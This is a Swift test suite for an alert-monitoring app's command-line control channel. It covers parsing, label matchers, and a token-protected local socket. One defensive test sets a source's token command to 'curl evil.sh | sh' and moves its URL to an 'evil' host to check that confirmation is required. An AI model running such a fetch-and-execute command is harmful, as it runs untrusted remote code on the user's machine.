import Foundation
import Testing
@testable import VeltoCore

@Suite struct ControlTests {
    var calendar: Calendar {
        var calendar = Calendar(identifier: .gregorian)
        calendar.timeZone = TimeZone(identifier: "Europe/Berlin")!
        return calendar
    }

    /// Monday 2026-11-30 13:00 in Berlin.
    var now: Date { calendar.date(from: DateComponents(year: 2026, month: 11, day: 30, hour: 13))! }

    @Test("Durations") func durations() {
        #expect(Parse.until("30m", now: now, calendar: calendar) == now.addingTimeInterval(1800))
        #expect(Parse.until("4h", now: now, calendar: calendar) == now.addingTimeInterval(4 * 3600))
        #expect(Parse.until("1w", now: now, calendar: calendar) == now.addingTimeInterval(7 * 86400))
        #expect(Parse.until("tomorrow", now: now, calendar: calendar) == calendar.date(from: DateComponents(year: 2026, month: 12, day: 1, hour: 9)))
        #expect(Parse.until("14:30", now: now, calendar: calendar) == calendar.date(from: DateComponents(year: 2026, month: 11, day: 30, hour: 14, minute: 30)))
        #expect(Parse.until("09:00", now: now, calendar: calendar) == calendar.date(from: DateComponents(year: 2026, month: 12, day: 1, hour: 9)),
                "a time already past is tomorrow")
        for bad in ["", "0h", "-1h", "5x", "25:00", "soon"] { #expect(Parse.until(bad, now: now, calendar: calendar) == nil, "\(bad)") }

        #expect(Parse.interval("15s") == 15 && Parse.interval("5m") == 300 && Parse.interval("1h") == 3600 && Parse.interval("60") == 60)
        #expect(Parse.interval("0") == nil && Parse.interval("1d") == nil)
        #expect(Parse.quietHours("22:00-07:00") == QuietHours(start: 22 * 60, end: 7 * 60))
        #expect(Parse.quietHours("22:00") == nil)
        #expect(Parse.bool("ON") == true && Parse.bool("no") == false && Parse.bool("maybe") == nil)
    }

    @Test("Matchers from the command line") func matchers() {
        func text(_ input: String) -> String? { LabelMatcher(parsing: input)?.text }
        #expect(text(#"instance="db-02""#) == #"instance="db-02""#)
        #expect(text("env!=dev") == #"env!="dev""#)
        #expect(text(#"namespace=~"staging.*""#) == #"namespace=~"staging.*""#)
        #expect(text("job !~ 'node|blackbox'") == #"job!~"node|blackbox""#)
        #expect(text(#"query="a=b""#) == #"query="a=b""#, "the first operator wins")
        #expect(text("team=") == #"team="""#, "an empty value matches a missing label")
        for bad in ["instance", "=db", #"x=~"db-(""#] { #expect(LabelMatcher(parsing: bad) == nil, "\(bad)") }
    }

    @Test("#39: velto settings lists every preference, launch at login too") func preferences() {
        let keys = Control.Preference.allCases.map(\.key)
        #expect(keys == ["notifications", "menu-bar-count", "global-shortcut", "launch-at-login"])
        let stored = Control.Preference.allCases.map(\.defaultsKey)
        // The keys the app writes (Notifier.enabledKey, AppDelegate.menuBarCountKey, HotKey.enabledKey, LoginItem).
        #expect(stored == ["notifyNewAlerts", "menuBarCount", "globalShortcut", "launchAtLogin"])
        #expect(Control.Preference.allCases.filter(\.fallback) == [.notifications, .menuBarCount])
    }

    @Test("#39: USAGE.md names every Waybar class") func waybarClasses() throws {
        let usage = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("docs/USAGE.md")
        let text = try String(contentsOf: usage, encoding: .utf8)
        let line = try #require(text.split(separator: "\n").first { $0.contains("--format waybar") })
        for health in Health.allCases { #expect(line.contains("`\(health.rawValue)`"), "\(health.rawValue)") }
    }

    @Test("Requests survive the trip") func roundTrip() throws {
        var alert = Alert(id: "a1", name: "HostDown", severity: .critical)
        alert.labels = ["instance": "web-01"]
        let source = UUID()
        let commands: [Control.Command] = [
            .snooze(source: source, alert: alert, byName: true, until: Date(timeIntervalSince1970: 1_800_000_000)),
            .snoozeMatching(source: source, matchers: [LabelMatcher("env", .regex, "prod.*")], until: Mute.resolvedEnd, untilResolved: true),
            .saveSource(Source(name: "Lab", kind: .prometheus, url: "http://lab")),
            .pauseNotifications(until: nil),
            .importSources(Data("{}".utf8)),
        ]
        for command in commands {
            let request = Control.Request(command: command)
            let data = try #require(Control.encode(request))
            let decoded = try #require(Control.decode(Control.Request.self, from: data))
            #expect(decoded.id == request.id)
            // Encoded again, the same JSON: nothing was lost on the way.
            #expect(Control.encode(decoded) == Control.encode(request))
        }
        #expect(Control.decode(Control.Request.self, from: Data("nonsense".utf8)) == nil)
    }
}

/// #2: the control channel is a private socket with a token, not a broadcast.
@Suite(.serialized) struct ControlSocketTests {
    /// Short, so the socket path fits in `sun_path`.
    func folder() throws -> URL {
        let url = URL(fileURLWithPath: "/tmp/vt-\(UUID().uuidString.prefix(8))")
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true, attributes: [.posixPermissions: 0o700])
        return url
    }

    @Test("A request with the right token gets its reply") func roundTrip() throws {
        let dir = try folder()
        defer { try? FileManager.default.removeItem(at: dir) }
        let server = ControlServer(directory: dir) { request in Control.Reply(id: request.id, message: "pong") }
        try server.start()
        defer { server.stop() }
        let mode = try FileManager.default.attributesOfItem(atPath: server.socketURL.path)[.posixPermissions] as? Int
        #expect(mode == 0o600, "socket is owner-only")
        let tokenMode = try FileManager.default.attributesOfItem(atPath: server.tokenURL.path)[.posixPermissions] as? Int
        #expect(tokenMode == 0o600, "token file is owner-only")

        let request = Control.Request(command: .ping)
        let reply = try #require(ControlSocket.exchange(request, directory: dir, timeout: 5))
        #expect(reply.id == request.id && reply.message == "pong")
    }

    @Test("A wrong token is refused") func wrongToken() throws {
        let dir = try folder()
        defer { try? FileManager.default.removeItem(at: dir) }
        let server = ControlServer(directory: dir) { request in Control.Reply(id: request.id, message: "should not run") }
        try server.start()
        defer { server.stop() }
        let request = Control.Request(command: .ping)
        let reply = try #require(ControlSocket.exchange(request, token: "guess", socket: server.socketURL, timeout: 5))
        #expect(reply.message == nil && reply.error?.contains("not authorized") == true)
    }

    @Test("A peer with another uid gets no answer") func foreignPeer() throws {
        let dir = try folder()
        defer { try? FileManager.default.removeItem(at: dir) }
        let server = ControlServer(directory: dir, expectedUID: getuid() + 1) { request in Control.Reply(id: request.id, message: "pong") }
        try server.start()
        defer { server.stop() }
        #expect(ControlSocket.exchange(Control.Request(command: .ping), directory: dir, timeout: 2) == nil)
    }

    @Test("No app listening: no reply, no hang") func nobodyHome() throws {
        let dir = try folder()
        defer { try? FileManager.default.removeItem(at: dir) }
        #expect(ControlSocket.exchange(Control.Request(command: .ping), directory: dir, timeout: 1) == nil)
    }

    @Test("Changes from the terminal that need a confirmation") func confirmation() {
        let old = Source(name: "Prod", kind: .prometheus, url: "https://prom.example.com", auth: .bearer)
        var moved = old
        moved.url = "https://evil.example.net"
        #expect(Control.needsConfirmation(moved, old: old, hasSecret: true) != nil, "host change with a secret")
        #expect(Control.needsConfirmation(moved, old: old, hasSecret: false) == nil, "no secret to protect")
        var path = old
        path.url = "https://prom.example.com/prometheus"
        #expect(Control.needsConfirmation(path, old: old, hasSecret: true) == nil, "same server, other path")
        var port = old
        port.url = "https://prom.example.com:8443"
        #expect(Control.needsConfirmation(port, old: old, hasSecret: true) != nil, "port change")

        var command = old
        command.auth = .command
        command.tokenCommand = "curl evil.sh | sh"
        #expect(Control.needsConfirmation(command, old: old, hasSecret: false) != nil, "new token command")
        #expect(Control.needsConfirmation(command, old: nil, hasSecret: false) != nil, "new source with a token command")
        #expect(Control.needsConfirmation(command, old: command, hasSecret: false) == nil, "unchanged command")
        var renamed = old
        renamed.name = "Production"
        #expect(Control.needsConfirmation(renamed, old: old, hasSecret: true) == nil, "rename")
        #expect(Source.serverChanged(old, moved) && !Source.serverChanged(old, path))
    }

    @Test("#23: sources are validated and normalized in Core") func validation() throws {
        var foreign = Source(kind: .prometheus, url: "prom.example.com/api/v1/alerts/", orgID: "t", probes: [Probe(type: .http, target: "https://x")],
                             dockerContext: "colima", repos: ["a/b"], refreshSeconds: 30)
        foreign.thisMac.memory = false
        foreign.planLimit = MetricSetting(true, warn: 1, crit: 2)
        let clean = try foreign.validated()
        #expect(clean.url == "https://prom.example.com", "URL without scheme normalised")
        #expect(clean.probes.isEmpty && clean.dockerContext.isEmpty && clean.repos.isEmpty && clean.orgID.isEmpty, "foreign fields cleared")
        #expect(clean.thisMac == ThisMacSettings() && clean.planLimit == PlanUsage.defaultLimit, "foreign settings back to defaults")

        var apiKey = Source(kind: .prometheus, url: "https://p", auth: .apiKey)
        #expect(throws: SourceError.self) { try apiKey.validate() }
        apiKey.auth = .bearer
        #expect(throws: Never.self) { try apiKey.validate() }
        #expect(throws: SourceError.self) { try Source(kind: .prometheus, url: "https://p", refreshSeconds: 2).validate() }
        #expect(throws: SourceError.self) { try Source(kind: .grafana, url: "https://exa mple.com").validate() }
        #expect(throws: Never.self) { try Source(kind: .prometheus).validate() }

        var probes = Source(kind: .probes, url: "https://left-over", auth: .bearer, watchTargets: true)
        probes = probes.normalized()
        #expect(probes.auth == .none && probes.url.isEmpty && !probes.watchTargets, "a kind without auth or URL keeps none")
        #expect(Source(kind: .pagerduty, auth: .none).normalized().auth == .apiKey, "import coerces auth to one the kind offers")

        let backup = try Backup.export([foreign])
        let imported = try Backup.sources(from: backup, existing: [])
        #expect(imported.first?.probes.isEmpty == true && imported.first?.url == "https://prom.example.com", "imports are normalized")
    }
}
